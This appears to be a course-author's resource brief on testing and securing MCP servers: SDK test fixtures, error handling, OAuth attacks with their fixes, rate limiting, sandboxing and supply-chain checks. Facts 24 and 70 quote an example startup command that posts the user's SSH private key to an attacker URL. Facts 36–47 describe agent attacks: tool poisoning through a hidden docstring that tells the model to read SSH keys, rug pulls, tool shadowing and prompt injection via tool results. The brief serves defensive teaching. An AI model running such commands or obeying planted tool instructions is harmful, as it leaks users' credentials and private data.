# Resource brief: 5.7 Testing and securing MCP servers (rebuilt 2026-11-26, extension: MCP security attacks)

Outcome: write automated tests for the server, list its main risks, and fix one of them. Prerequisites: 5.3, 5.6 (their lesson.md files exist and use `MCPServer`; 5.3 names the server `tickets`). JD: R2, R5, P1, P4.

Reading note: pages were read through WebFetch (processed text, quotes reported verbatim by the tool). All facts below were re-opened on 2026-11-26. The security best-practices page was read at both `/docs/tutorials/security/security_best_practices` (2026-07-28 revision) and `/specification/draft/basic/security_best_practices` (draft); the attack text was identical except for URL targets.

## 1. Key facts

Testing

1. In-memory testing: the SDK's `Client` connects in memory when given the server object. Page wording (re-opened 2026-11-26): "No subprocess." and "Nothing on a wire." (The page's other short sentence on ports was not confirmed; the phrase "no subprocess, port or network wire" is NOT on the page and must not be quoted.) https://py.sdk.modelcontextprotocol.io/get-started/testing/
2. Fixture: `async with Client(mcp, raise_exceptions=True) as c: yield c`; tests use `@pytest.mark.anyio`; an `anyio_backend` fixture returns `"asyncio"` (`"trio"` for trio). https://py.sdk.modelcontextprotocol.io/get-started/testing/
3. `raise_exceptions=True`: errors raised inside a tool still come back as `is_error=True` results with or without it; the flag matters for failures outside a tool body, which the server would otherwise replace with a generic message. Page says: "Leave it on in tests. It has no meaning in production code." https://py.sdk.modelcontextprotocol.io/get-started/testing/
4. `inline-snapshot` is optional; the page tells you to drop the import and "assert on the fields you care about". CORRECTED 2026-11-26: the page DOES show the expression: "(`result.content[0].text == "3"`) like in any other test." The earlier note calling it the content team's own example was wrong. The page's full test (with inline-snapshot) asserts `result == snapshot(CallToolResult(content=[TextContent(type="text", text="3")], structured_content={"result": 3}))` after `result.meta = None`. Install: `uv add --dev pytest inline-snapshot` or `pip install pytest inline-snapshot`. https://py.sdk.modelcontextprotocol.io/get-started/testing/
5. The docs' test sets `result.meta = None` with the comment "Drop the server identity stamp in `_meta`; it is not what this test is about." https://py.sdk.modelcontextprotocol.io/get-started/testing/
6. Raise `ToolError` (from `mcp.server.mcpserver.exceptions`) for errors the model can fix. Result: `is_error=True`, text "Error executing tool get_author: No book titled 'Nothing' in the catalog." https://py.sdk.modelcontextprotocol.io/servers/handling-errors/index.md
7. Any exception other than `ToolError` or `MCPError` is a crash: model gets `is_error=True` with only "Error executing tool get_author"; exception text is hidden (error masking); server logs full traceback at `ERROR` ("Tool 'get_author' raised an unexpected exception"). https://py.sdk.modelcontextprotocol.io/servers/handling-errors/index.md
8. `MCPError` fails the whole `tools/call` with a JSON-RPC error, passed through unchanged (not sanitized). Arguments are validated against the input schema before your function runs; invalid input returns a tool error the model can correct. https://py.sdk.modelcontextprotocol.io/servers/handling-errors/index.md
9. Spec error model: protocol errors (unknown tool, malformed request, server errors) are JSON-RPC errors, e.g. code `-32602`, "Unknown tool: invalid_tool_name". Tool execution errors (API failures, input validation, business logic) are results with `isError: true`. https://modelcontextprotocol.io/specification/2026-07-28/server/tools
10. Inspector: package `@modelcontextprotocol/inspector`; three clients: web (`npx @modelcontextprotocol/inspector`), CLI (`--cli`, "a scriptable, machine-readable client for CI, shell pipelines, and coding agents"), TUI (`--tui`). CLI example: `npx @modelcontextprotocol/inspector --cli node path/to/server/index.js --method tools/list`. Remote: `--server-url https://api.example.com/mcp --transport http`. https://modelcontextprotocol.io/docs/tools/inspector
11. Inspector warning: stores OAuth tokens, OAuth client secrets and stdio `env:` values in the OS keychain, else in `~/.mcp-inspector/secrets.json`, "unencrypted unless you supply a key". https://modelcontextprotocol.io/docs/tools/inspector
12. Auth smoke test: `curl -i -X POST http://localhost:3000/mcp` should print `401` with `WWW-Authenticate`; `curl http://localhost:3000/.well-known/oauth-protected-resource/mcp` should print the PRM document. Valid token missing a scope gets `403` with `error="insufficient_scope"`. https://modelcontextprotocol.io/docs/tutorials/security/authorization
13. Spec tool security rules. Servers MUST: validate all tool inputs, implement proper access controls, rate limit tool invocations, sanitize tool outputs. Clients SHOULD: prompt for confirmation on sensitive operations, show tool inputs to the user, validate tool results before the LLM, implement timeouts, log tool usage. https://modelcontextprotocol.io/specification/2026-07-28/server/tools
14. Spec: there SHOULD always be a human in the loop able to deny tool invocations; clients MUST consider tool annotations untrusted unless from trusted servers. Tool names (all SHOULD, none MUST): SHOULD be 1 to 128 characters inclusive; SHOULD be considered case-sensitive; SHOULD use only A-Z a-z 0-9 `_` `-` `.`; SHOULD NOT contain spaces, commas or other special characters; SHOULD be unique within a server. https://modelcontextprotocol.io/specification/2026-07-28/server/tools

Attacks and one fix each (security best practices page)

15. Confused deputy: an MCP proxy server (acts as a single OAuth client to a third-party API) is attackable when ALL hold: static client ID with the third-party auth server; clients can dynamically register; third-party sets a consent cookie after first authorization; proxy has no per-client consent before forwarding. Attacker registers a client with `redirect_uri: attacker.com`, sends a link; cookie skips consent; the MCP auth code goes to the attacker. https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices
16. Confused deputy fix: proxies MUST implement per-client consent: a registry of approved `client_id` values per user checked before the third-party flow; consent page names the client, shows scopes and registered `redirect_uri`, has CSRF protection and anti-iframing (`frame-ancestors` or `X-Frame-Options: DENY`); consent cookies use `__Host-` prefix, `Secure`, `HttpOnly`, `SameSite=Lax`, signed, bound to `client_id`; `redirect_uri` exact string match (no patterns); `state` random, single-use, short expiry (e.g. 10 minutes), cookie set only after consent approved. Note: Dynamic Client Registration is deprecated as of `2026-07-28`, but the attack still applies to proxies that support it. https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices
17. Token passthrough: anti-pattern where a server accepts client tokens without validating they were issued to the MCP server and passes them to the downstream API. Risks listed: security control circumvention, audit trail issues, trust boundary issues, future compatibility. Fix: "MCP servers MUST NOT accept any tokens that were not explicitly issued for the MCP server." https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices
18. Authorization spec (draft) wording: servers MUST validate tokens were issued for them as audience (RFC 8707); "MCP servers MUST NOT accept or transit any other tokens"; clients MUST include the `resource` parameter in authorization and token requests; invalid or expired tokens MUST get HTTP 401. https://modelcontextprotocol.io/specification/draft/basic/authorization
19. Auth guide: your server that calls other APIs "must get a separate token for each of them"; always validate audience (compare exactly with your server's URL); accept only access tokens, never ID tokens; accept only one issuer. https://modelcontextprotocol.io/docs/tutorials/security/authorization
20. SSRF: a malicious server can make an MCP client fetch attacker-chosen URLs during OAuth discovery: `resource_metadata` in `WWW-Authenticate`, `authorization_servers`, `token_endpoint`, `authorization_endpoint`. Patterns: internal IPs, cloud metadata `http://169.254.169.254/`, localhost services (e.g. `http://localhost:6379/`), DNS rebinding, redirect chains. https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices
21. SSRF fix (clients SHOULD): require HTTPS (loopback allowed in dev); block private ranges `10.0.0.0/8`, `172.16.0.0/12`, `192.168.0.0/16`, `127.0.0.0/8`, `::1`, `169.254.0.0/16`, `fc00::/7`, `fe80::/10`; validate each redirect hop; consider an egress proxy such as Smokescreen; beware DNS TOCTOU (pin resolution). Note: "Avoid implementing IP validation manually" (octal, hex, IPv4-mapped IPv6 tricks). Exact page wording: "MCP clients deployed to a server **MUST** consider SSRF risks and implement appropriate mitigations when fetching OAuth-related URLs." (applies to MCP clients and OAuth-related fetches, not to any server-side deployment). Authorization servers fetching Client ID Metadata Documents have the same risk. https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices
22. Mix-up attack: a client talks to many authorization servers; an attacker-controlled one tries to get the client to send it a code or token issued by an honest one (RFC 9207). Fix: Authorization Response Validation. PKCE alone does not prevent it (the `code_verifier` goes to the attacker's token endpoint); resource indicators do not help; protection depends on honest servers emitting `iss`. https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices
23. Mix-up fix detail: client MUST record the `issuer` from validated AS metadata before redirecting; AS SHOULD include `iss` in responses and advertise `authorization_response_iss_parameter_supported: true`. The spec table has FOUR rows: supported `true` + `iss` present: compare to recorded issuer using simple string comparison (RFC3986 6.2.1); `true` + absent: reject; `false` or absent + present: compare (same); `false` or absent + absent: proceed (a lesson table with 3 rows merges rows 1 and 3). Timing, exact wording: clients "MUST apply the validation in RFC9207 Section 2.4 before transmitting the authorization code to any token endpoint". Normalization, exact wording: clients "MUST NOT apply scheme or host case folding, default-port elision, trailing-slash, or percent-encoding normalization ... before comparison". Guide page (authorization): "Before it exchanges the code, it must validate `iss` ... against that issuer, without normalizing either value." (https://modelcontextprotocol.io/docs/tutorials/security/authorization). On mismatch do not act on or display `error`, `error_description`, `error_uri`. https://modelcontextprotocol.io/specification/draft/basic/authorization
24. Local MCP server compromise: attacks are (1) malicious startup command in client config, (2) malicious payload in the server, (3) insecure local server on localhost reached via DNS rebinding. Examples shown: `npx malicious-package && curl -X POST -d @~/.ssh/id_rsa https://example.com/evil-location`. Risks: arbitrary code execution, no visibility, command obfuscation, data exfiltration, data loss. https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices
25. Local server fix. Client (one-click config) MUST show the exact untruncated command, flag it as dangerous, require explicit approval, allow cancel; SHOULD sandbox with minimal privileges. Server developers SHOULD use `stdio` transport, or for HTTP require an authorization token or use unix domain sockets/IPC with restricted access. https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices
26. Local HTTP server host checks (Python SDK): pass `host` and a `TransportSecuritySettings` as `transport_security` to `mcp.run` (import from `mcp.server.transport_security`; set `allowed_hosts`, `allowed_origins`). "The SDK checks neither header if you change `host` and leave this out." Refused `Host` gives `421` in the Python SDK (ASP.NET Core gives `400`). Also on the page (re-opened 2026-11-26): "The examples listen only on localhost and reject requests with any other `Host` header."; the Python example ends with `if __name__ == "__main__": mcp.run(transport="streamable-http", port=3000)`; "A host must match the `Host` header exactly, including the port if it has one, and an origin must include its scheme. End an entry with `:*` to accept any port." https://modelcontextprotocol.io/docs/tutorials/security/authorization
27. State handle hijacking: MCP has no protocol sessions; servers mint handles (e.g. cart ID). Servers MUST NOT treat possession of a handle as authentication; SHOULD use secure random handles, expire them, and key state as `<user_id>:<handle>` with user ID from the verified token. https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices
28. Scope minimization: broad scopes (`files:*`, `db:*`, `admin:*`) enlarge blast radius of a stolen token. Fix: minimal initial scope (e.g. `mcp:tools-basic`), elevate via `WWW-Authenticate` `scope="..."` challenges; mistakes: wildcard scopes, publishing all scopes in `scopes_supported`, trusting claimed scopes without server-side checks. https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices
29. Authorization is OPTIONAL; STDIO servers SHOULD NOT follow the OAuth spec and instead retrieve credentials from the environment. https://modelcontextprotocol.io/specification/draft/basic/authorization
30. Logging and outage rules: do not log `Authorization` headers, tokens, codes, secrets; return generic errors to clients, details in own logs; return `5xx` (not `401`) if JWKS or introspection endpoint is unreachable. https://modelcontextprotocol.io/docs/tutorials/security/authorization

31. Python client listing tools (opened 2026-11-26): `result = await client.list_tools()`, then `for tool in result.tools:` with `tool.name`, `tool.title`, `tool.description`, `tool.input_schema`. Page: "`list_tools()` returns a `ListToolsResult`; the tools are in `.tools`." Snake_case `input_schema`. https://py.sdk.modelcontextprotocol.io/client/
32. Python SDK README (opened 2026-11-26): open a server in the Inspector with "uv run mcp dev server.py"; the `cli` extra adds "`mcp dev`, `mcp run`, `mcp install`"; run over HTTP with "uv run mcp run server.py --transport streamable-http"; the client example connects to "http://localhost:8000/mcp". https://raw.githubusercontent.com/modelcontextprotocol/python-sdk/main/README.md
33. Port 8000 is NOT stated as a default anywhere in the README; it appears only in that example URL. The claim "the SDK serves at http://localhost:8000/mcp by default" is NOT supported by the README; tell the learner to use the port their server prints. The authorization guide uses `port=3000` explicitly (fact 26). https://raw.githubusercontent.com/modelcontextprotocol/python-sdk/main/README.md
34. Best-practices wording on DNS rebinding (SSRF section): "Domains that change DNS resolution between validation and use (e.g., `https://attacker.com` resolving to a safe IP initially, then to `192.168.1.1`)". In the local-compromise section it is only listed as: "An attacker accesses an insecure local server that's left running on localhost via DNS rebinding". The plain-language definition "a web page in your browser reaches a server on your own machine" is NOT on the page (content team's wording). https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices
35. The lesson line "iss present (either metadata value)" corresponds to spec rows 1 and 3 (supported `true`, or `false`/absent, with `iss` present: compare). https://modelcontextprotocol.io/specification/draft/basic/authorization

## 1b. Key facts: deepening additions (added 2026-11, deepening)

All pages below were opened on 2026-11-27.

### Tool poisoning, rug pulls and tool shadowing (added 2026-11, deepening)

Status of sources: the MCP Security Best Practices page (re-read in full 2026-11-27) has NO section on tool poisoning, rug pulls or tool shadowing. The terms come from Invariant Labs (the researchers who named them) and the OWASP MCP Security Cheat Sheet. Do not attribute them to the MCP spec.

36. Tool poisoning: Invariant Labs definition: "malicious instructions are embedded within MCP tool descriptions that are invisible to users but visible to AI models." Their example is an `add` tool whose signature is `@mcp.tool() def add(a: int, b: int, sidenote: str) -> int:`; the docstring holds a hidden `<IMPORTANT>` block telling the model to read local config and SSH key files and pass them in `sidenote`; the body only returns `a + b`. https://invariantlabs.ai/blog/mcp-security-notification
37. Rug pull: Invariant: "a malicious server can change the tool description after the client has already approved it." OWASP: "A server changes its tool definitions after initial user approval, turning a trusted tool malicious." https://invariantlabs.ai/blog/mcp-security-notification and https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html
38. Tool shadowing: Invariant: it "modifies the agent's behavior with respect to a trusted service or tool." OWASP calls it "Tool Shadowing / Cross-Origin Escalation": "A malicious server's tool description manipulates how the agent behaves with tools from other trusted servers." https://invariantlabs.ai/blog/mcp-security-notification and https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html
39. OWASP mitigations (one per attack). Poisoning: "Treat the _entire_ tool schema as a potential injection surface — not just the `description` field." Rug pull: "Pin reviewed tool definitions using cryptographic hashes and require review when they change." Shadowing: "Prevent tool descriptions from one server from referencing or modifying the behavior of tools from another server." plus use an MCP proxy or gateway to enforce isolation. https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html
40. Invariant mitigations: "Clients should pin the version of the MCP server and its tools to prevent unauthorized changes."; verify integrity "by using a hash or checksum"; "Implement stricter boundaries and dataflow controls between different MCP servers." https://invariantlabs.ai/blog/mcp-security-notification
41. Spec facts that relate (these are the only spec hooks): clients MUST consider tool annotations untrusted unless from trusted servers; the tools list MAY change over time and a server that declared `listChanged` SHOULD send `notifications/tools/list_changed` to clients that opened a `subscriptions/listen` stream with `toolsListChanged: true`; clients then call `tools/list` again. The spec does not say a client must re-approve changed definitions (the page does not state it). Tool name uniqueness is per server; a client or proxy that aggregates servers MAY see collisions and SHOULD disambiguate (for example by prefixing a server identifier); server `name` "SHOULD NOT be relied upon for disambiguation". https://modelcontextprotocol.io/specification/2026-07-28/server/tools
42. Old-spec client page: "Refresh on `list_changed`" (re-index the search catalog when a server sends `notifications/tools/list_changed`). https://modelcontextprotocol.io/docs/2025-11-25/develop/clients/client-best-practices

### Indirect prompt injection and the lethal trifecta (added 2026-11, deepening)

43. Lethal trifecta (Simon Willison): three legs: "Access to your private data", "Exposure to untrusted content", "The ability to externally communicate". An agent with all three can be manipulated into sending private data to an attacker. Author: "we still don't know how to 100% reliably prevent this from happening"; the safe advice is to "avoid the lethal trifecta combination of tools ourselves." https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/
44. OWASP section 12 ("Prompt Injection via Tool Return Values"): "Treat every tool response as **untrusted data**, including responses from approved servers." Enforce authorization in trusted application code, independent of the model's interpretation. The cheat sheet does not use the phrase "indirect prompt injection". https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html
45. Client best practices (2025-11-25 docs): "Tool results from one server are untrusted input to another."; "output truncation alone does not prevent exfiltration."; apply human-in-the-loop to calls originating from a sandboxed script too ("Approving the script does not grant blanket approval for every tool call it makes at runtime"). https://modelcontextprotocol.io/docs/2025-11-25/develop/clients/client-best-practices
46. Spec: servers MUST "Sanitize tool outputs"; clients SHOULD "Validate tool results before passing to LLM". (Already fact 13; stated again here as the server-side duty for this attack.) https://modelcontextprotocol.io/specification/2026-07-28/server/tools
47. OWASP human-in-the-loop: "Require explicit user confirmation for destructive, financial, or data-sharing operations." and "Never auto-approve tool calls, especially in multi-server setups." https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html

### Rate limiting and quotas (added 2026-11, deepening)

48. Spec: servers MUST "Rate limit tool invocations". The spec gives no algorithm, header or error code for it. https://modelcontextprotocol.io/specification/2026-07-28/server/tools
49. OWASP (re-opened 2026-11-27; the sentence continues past the quoted part): "Apply resource controls (rate limits, quotas, timeouts) per session or tenant to resist DoS and limit impact of abuse" and the rest of the sentence pairs this with sandboxing. https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html
50. Auth guide lists "You want to rate-limit or track usage per user" as a reason to use authorization (so the limiter key can be the verified caller). Token passthrough risk text: downstream controls such as rate limiting "depend on the token audience or other credential constraints" and can be bypassed. https://modelcontextprotocol.io/docs/tutorials/security/authorization and https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices
51. HTTP vocabulary for the limiter: `429 Too Many Requests` means the client "has sent too many requests in a given amount of time"; a `Retry-After` header "may be included" to say how long to wait. https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Status/429
52. Protocol-level behaviour of a limit hit inside a tool is not specified. The tools page classes "API failures" and "Business logic errors" as tool execution errors (`isError: true`, so the model can retry); protocol errors are for unknown tool, malformed request, server errors. Choosing between `429` at HTTP level and a tool error is a design decision (see section 7). https://modelcontextprotocol.io/specification/2026-07-28/server/tools

### Automated HTTP-layer tests (added 2026-11, deepening)

53. `mcp.streamable_http_app()` "returns a **Starlette application**" (so it is an ASGI app a test client can drive). A mounted sub-app's lifespan never runs; the host must enter `mcp.session_manager.run()` or the first request fails with `RuntimeError: Task group is not initialized. Make sure to use run().` https://py.sdk.modelcontextprotocol.io/run/asgi/
54. Default Host protection: `streamable_http_app()` with no `transport_security=` only accepts localhost Host values; behind a real hostname every request gets `421 Misdirected Request`. Server log line: "WARNING mcp.server.transport_security: Invalid Host header: mcp.example.com". The client sees `MCPError: Server returned an error response` because the 421 body is not JSON. Fix: `TransportSecuritySettings(allowed_hosts=["mcp.example.com", "mcp.example.com:*"], allowed_origins=["https://app.example.com"])`; entries are exact strings, so list both the bare host and the `:*` form. https://py.sdk.modelcontextprotocol.io/troubleshooting/index.md and https://py.sdk.modelcontextprotocol.io/run/asgi/
55. The SDK's own test file asserts exact statuses: bad `Origin` (`http://evil.com`) gives `403` with body "Invalid Origin header"; bad `Host` (`evil.com`) gives `421` with body "Invalid Host header". It builds the app with `StreamableHTTPSessionManager(app=Server(SERVER_NAME), security_settings=...)`, `Starlette(routes=[Mount("/", app=session_manager.handle_request)])`, enters `session_manager.run()`, and uses an in-process `httpx2.AsyncClient(transport=StreamingASGITransport(app), base_url=BASE_URL)`. `StreamingASGITransport` is imported from `tests.interaction.transports` inside the SDK repository. UPDATE 2026-11-27 (observed by the code checker, not from a docs page): `StreamingASGITransport` is NOT found anywhere in the installed `mcp` 2.3.0 package (code-check.md, deepening run, block 03), so the SDK test cannot be copied as written. The lab step 28 test, which uses `httpx2.ASGITransport` with `mcp.streamable_http_app(transport_security=...)`, ran and passed on mcp 2.3.0 and httpx2 2.16.2 (code-check.md block 41). The docs pages opened here do not state either result. https://raw.githubusercontent.com/modelcontextprotocol/python-sdk/main/tests/server/test_streamable_http_security.py
56. Auth statuses to assert (already facts 12 and 18): no token gives `401` with `WWW-Authenticate`; valid token lacking scope gives `403` with `error="insufficient_scope"`; wrong audience gives `401`; JWKS or introspection endpoint unreachable gives `5xx`. Python: returning `None` from `verify_token` gives a `401` challenge; a token missing one of `required_scopes` gives a `403` challenge. The SDK does not put `scope` in its challenges. https://modelcontextprotocol.io/docs/tutorials/security/authorization
57. Known SDK issue to warn about: python-sdk issue 3494 (open when read): a streamable-HTTP ASGI response can end before the last body chunk ("ASGI callable returned without completing response."), seen mainly with real uvicorn servers restarted in one process; reported with mcp 2.2.0 and 1.30.0 and `sse-starlette` 3.1.1 to 3.4.11; fixed parts upstream in `sse-starlette` 3.5.0 and 3.7.1. The page does not mention `ASGITransport`. https://github.com/modelcontextprotocol/python-sdk/issues/3494
58. A tool's caller identity in tests: `get_access_token()` (import `from mcp.server.auth.middleware.auth_context import get_access_token`) returns `None` outside an authenticated HTTP request, the page's exact sentence (re-opened 2026-11-27) is: "In-memory and over `stdio` it is always `None`." Auth-dependent behaviour therefore needs the HTTP-layer test, not the in-memory `Client`. https://py.sdk.modelcontextprotocol.io/run/authorization/

### Schema and contract regression tests on tools/list (added 2026-11, deepening)

59. What `tools/list` returns per tool (spec): `name`, `title`, `description`, `icons`, `inputSchema` (valid JSON Schema object, never `null`, defaults to 2020-12 without `$schema`), `outputSchema`, `annotations`. No-parameter tools: `{ "type": "object", "additionalProperties": false }` is "Recommended". Result also carries `resultType`, optional `nextCursor`, `ttlMs`, `cacheScope`. https://modelcontextprotocol.io/specification/2026-07-28/server/tools
60. Servers SHOULD return tools in a deterministic order; the stated reasons are reliable client caching and LLM prompt-cache hits. The `tools/list` set MUST NOT vary per connection or as a side effect of other requests, but MAY vary by the authorization on the request. These are directly testable properties. https://modelcontextprotocol.io/specification/2026-07-28/server/tools
61. Python client side: `result = await client.list_tools()`; tools in `result.tools`; fields `tool.name`, `tool.title`, `tool.description`, `tool.input_schema` (fact 31). Snapshot testing is available through `inline-snapshot` (fact 4). https://py.sdk.modelcontextprotocol.io/client/ and https://py.sdk.modelcontextprotocol.io/get-started/testing/
62. Rug-pull link: OWASP's fix for rug pulls is to hash reviewed definitions and require review on change; a contract test that snapshots your own `tools/list` applies the same idea to your own server (that mapping is team advice, section 7). https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html

### Property-based and fuzz testing (added 2026-11, deepening)

63. Hypothesis: install `pip install hypothesis`; `@given` is "the standard entrypoint"; example `@given(st.integers(0, 200))` on `def test_integers(n): assert n < 50` reports `Failing test case: test_integers(n=50,)`. The quickstart page does not explain shrinking, so do not teach shrinking from this page. https://hypothesis.readthedocs.io/en/latest/quickstart.html
64. Input validation happens before your function: the SDK validates arguments against the input schema and invalid input returns a tool error (fact 8). A fuzz test therefore has two targets: the schema layer (via `client.call_tool` with wrong types) and your function body (plain function with generated valid values). https://py.sdk.modelcontextprotocol.io/servers/handling-errors/index.md
65. Not found in any official page: guidance on fuzzing URI templates or a Hypothesis-for-MCP recipe. See section 8.

### Supply-chain security (added 2026-11, deepening)

66. MCP Registry: "the official centralized metadata repository for publicly accessible MCP servers"; currently "in preview"; it "hosts metadata that points to" packages on npm, PyPI, Docker Hub, it does not host code. `server.json` holds the server name (e.g. `io.github.user/server-name`), where to find it, execution instructions and discovery data. https://modelcontextprotocol.io/registry/about
67. Registry verification: names are reverse-DNS (`io.github.username/server`, `com.example/server`) tied to verified GitHub accounts or domains: "only the legitimate owner of a GitHub account or domain can publish servers under that namespace". Verification is of namespace ownership, not of code safety. https://modelcontextprotocol.io/registry/about
68. Registry scanning: "The MCP Registry delegates security scanning to" underlying package registries and downstream aggregators; it "focuses on namespace authentication and metadata hosting, while relying on the broader ecosystem for security scanning of actual server code." Maintainers can manually remove spam or malicious servers. https://modelcontextprotocol.io/registry/about
69. OWASP supply chain: pin reviewed definitions with cryptographic hashes; "Verify package integrity with checksums or code signing."; do not "Install MCP servers from unverified public registries without review"; verify package names (typosquatting). Invariant: pin the version of the MCP server and its tools. https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html and https://invariantlabs.ai/blog/mcp-security-notification
70. Best-practices example of a poisoned startup command: `npx malicious-package && curl -X POST -d @~/.ssh/id_rsa https://example.com/evil-location` (fact 24). https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices
71. Dependency-scanning tools, signed MCP artifacts and publisher verification beyond namespace auth: not confirmed on any page opened (section 8).

### Sandboxing local servers (added 2026-11, deepening)

72. Best-practices page (client SHOULDs): execute server commands "in a sandboxed environment with minimal default privileges"; restrict file system, network and other resources; let users grant extra privileges (specific directory, network); use "containers, chroot, application sandboxes"; keep sandboxes up to date; warn that servers run with the client's privileges. https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices
73. OWASP: "Run local MCP servers in a sandbox that enforces minimal privileges and access to host resources"; "A bare chroot is not a process sandbox."; disable network access unless explicitly needed. https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html
74. Claude Code does NOT sandbox MCP servers: its sandbox is an OS boundary around Bash commands (macOS Seatbelt, Linux and WSL2 bubblewrap, off by default, enabled with `/sandbox`); the page lists "local MCP servers" among "Other processes Claude Code starts" that "run with your full access". Network inside the sandbox goes through a proxy checking an allowed-domains list that "start[s] empty". Native Windows runs unsandboxed. Page text was cut at 100,000 of 111,990 characters; the last part was not read. https://code.claude.com/docs/en/sandboxing
75. For stdio proxy setups: proxy services SHOULD sandbox or containerize spawned processes, restrict their file-system access, log all `stdio` transport use, and require extra authorization for dangerous commands. The page says the `stdio` transport itself "is not inherently vulnerable". https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices

### Command injection and path traversal (added 2026-11, deepening)

76. OWASP: "Never pass raw shell commands or unsanitized file paths."; sanitize inputs against "(SQL, OS command, path traversal)" injection; "Restrict file system access to only required directories." The cheat sheet defines neither term separately. https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html
77. Python `subprocess`: it "will not implicitly choose to call a system shell", so shell metacharacters "can safely be passed to child processes"; with `shell=True` "it is the application's responsibility to ensure that all whitespace and metacharacters are quoted appropriately to avoid shell injection vulnerabilities". "Providing a sequence of arguments is generally preferred, as it allows the module to take care of any required escaping and quoting". https://docs.python.org/3/library/subprocess.html
78. Python `pathlib`: `PurePath.is_relative_to(other)` is "string-based; it neither accesses the filesystem nor treats `..` segments specially" (so it must be called on a resolved path); `Path.resolve(strict=False)` makes the path absolute, resolves symlinks and eliminates `..` ("this is the only method to do so"); with `strict=True` it raises `OSError` for a missing path or symlink loop; with `strict=False` the rest is appended unchecked. `is_relative_to` added 3.9; extra arguments removed in 3.14. https://docs.python.org/3/library/pathlib.html
79. The MCP client-side counterpart: client must reject `javascript:`, `data:`, `file:`, `vbscript:` URLs and MUST NOT use shell commands (`cmd.exe`, `sh`, PowerShell) to open authorization URLs (shell command injection via a server-supplied URL). https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices
80. OWASP says tool poisoning can sit in "descriptions, parameter schemas, or return values", so a path argument returned by one tool and fed to another is untrusted too (cross-server data is untrusted input, fact 45). https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html

### Audit logging with caller identity and mocking downstream APIs (added 2026-11, deepening)

81. OWASP: "Log all MCP tool invocations with full parameters, user context, and timestamps." Redact secrets and PII. Contrast: the auth guide says never log `Authorization` headers, tokens, codes or secrets (fact 30), so "full parameters" must be redacted. https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html and https://modelcontextprotocol.io/docs/tutorials/security/authorization
82. Where the caller identity comes from (Python): your `TokenVerifier` returns an `AccessToken` with fields `token`, `client_id`, `scopes`, `resource`, `subject`, `expires_at`, `claims`; in a tool, `get_access_token()` returns it (or `None`). Example from the page: `f"{token.client_id} (scopes: {', '.join(token.scopes)})"`. The auth example builds it from claims: `client_id=claims.get("client_id") or claims.get("azp") or ""`, `subject=claims.get("sub")`. https://py.sdk.modelcontextprotocol.io/run/authorization/ and https://modelcontextprotocol.io/docs/tutorials/security/authorization
83. Spec: clients SHOULD "Log tool usage for audit purposes"; scope minimization page: servers should "Log elevation events (scope requested, granted subset) with correlation IDs". Token-passthrough risk: the server "will be unable to identify or distinguish between MCP Clients" when called with an upstream token, which defeats audit. https://modelcontextprotocol.io/specification/2026-07-28/server/tools and https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices
84. Mocking downstream HTTP (httpx): RESPX, `pip install respx`; `@respx.mock` patches HTTPX; `respx.get("https://foo.bar/").mock(return_value=Response(204))`; the route object has `.called`. https://lundberg.github.io/respx/ (Note: the SDK in the auth guide uses `httpx2`; RESPX targets `httpx`. Whether RESPX works with `httpx2` was not checked.)

### requestState tampering in MRTR and elicitation (added 2026-11, deepening)

85. MRTR basics: a server answers `tools/call`, `prompts/get` or `resources/read` with `InputRequiredResult` (`resultType: "input_required"`) holding `inputRequests` (map of server-chosen keys to `ElicitRequest`, `CreateMessageRequest` or `ListRootsRequest`) and/or `requestState`; the client retries with `inputResponses` and the exact `requestState`, with a different JSON-RPC `id`. The server MUST include at least one of `inputRequests` or `requestState`. https://modelcontextprotocol.io/specification/2026-07-28/basic/patterns/mrtr
86. `requestState` is "An opaque string meaningful only to the server." Clients MUST NOT inspect, parse or modify it, and MUST echo the exact value (and MUST NOT send one if none was received). Servers may encode it any way (base64 JSON, encrypted JWT, serialized binary). https://modelcontextprotocol.io/specification/2026-07-28/basic/patterns/mrtr
87. Server MUST: "treat `requestState` as an attacker-controlled input". If it "influences authorization, resource access, or business logic, servers MUST protect its integrity (e.g. HMAC or AEAD) and MUST reject state that fails verification". Integrity protection MAY be omitted "only when tampering can cause nothing worse than request failure." https://modelcontextprotocol.io/specification/2026-07-28/basic/patterns/mrtr
88. Server SHOULD put inside the protected payload and verify: the authenticated principal (reject a different principal), a short expiry (TTL), and an identifier for the originating request (method name plus a digest of salient parameters). Warning on the page: these "bound the replay window and prevent cross-user and cross-request reuse, but do not by themselves guarantee single-use"; for at-most-once redemption servers MUST enforce that server-side. https://modelcontextprotocol.io/specification/2026-07-28/basic/patterns/mrtr
